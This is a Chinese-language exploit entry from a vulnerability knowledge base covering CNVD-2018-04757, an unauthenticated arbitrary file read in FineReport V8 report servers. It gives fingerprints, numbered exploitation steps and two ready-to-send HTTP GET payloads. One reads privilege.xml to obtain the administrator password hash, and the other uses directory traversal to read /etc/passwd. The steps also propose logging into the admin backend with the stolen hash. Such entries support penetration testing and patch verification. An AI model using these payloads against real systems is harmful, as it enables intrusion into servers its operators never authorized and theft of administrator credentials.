---
title: 帆软FineReport V8 任意文件读取
severity: high
product: finereport
versions: v8.0
ports: 8075
keywords: CNVD-2018-04757, file_read, 无需认证, 国产, FineReport, 帆软, ReportServer, get_geo_json, finereport
entry: 访问目标 /WebReport/ReportServer 确认帆软报表服务存在
verified: false
sources: WgpSec AboutSecurity · Vuln/web/finereport/CNVD-2018-04757.md
---

## 指纹

- FineReport
- 帆软
- ReportServer
- get_geo_json

## 漏洞描述

帆软FineReport V8 的 chart 和 fs_remote_design 接口存在任意文件读取漏洞，可读取 privilege.xml 获取管理员密码哈希。

## 影响版本

- v8.0

## 前置条件

- 无需登录认证
- 目标运行帆软FineReport V8，存在 `/WebReport/ReportServer` 接口

## 利用步骤

1. 访问目标 `/WebReport/ReportServer` 确认帆软报表服务存在
2. 通过 `op=chart&cmd=get_geo_json` 接口读取 `privilege.xml` 获取管理员密码哈希
3. 或通过 `op=fs_remote_design&cmd=design_list_file` 接口配合目录穿越读取系统任意文件
4. 利用获取的管理员哈希登录后台或直接利用敏感文件内容

## Payload

```http
GET /WebReport/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml HTTP/1.1
Host: target
```

```http
GET /WebReport/ReportServer?op=fs_remote_design&cmd=design_list_file&file_path=../../../../../../etc/passwd&current_dir=/ HTTP/1.1
Host: target
```

读取 `privilege.xml` 可获取管理员密码哈希。

## 验证方法

响应中包含文件内容（privilege.xml 或 /etc/passwd）。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/finereport/CNVD-2018-04757.md`
